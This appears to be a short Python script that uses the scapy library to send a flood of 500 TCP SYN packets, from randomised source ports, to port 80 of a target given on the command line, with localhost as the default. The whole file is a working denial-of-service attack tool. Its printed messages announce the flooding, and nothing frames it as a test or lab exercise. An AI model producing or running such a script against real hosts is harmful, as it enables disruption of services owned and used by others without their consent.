from scapy.all import IP, TCP, send
import random, sys

target = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
port, count = 80, 500

print(f"Flooding {target}:{port} with {count} SYN packets...")
pkts = [IP(dst=target)/TCP(sport=random.randint(1024, 65535), dport=port, flags="S")
        for _ in range(count)]
send(pkts, verbose=False)
print("Done.")
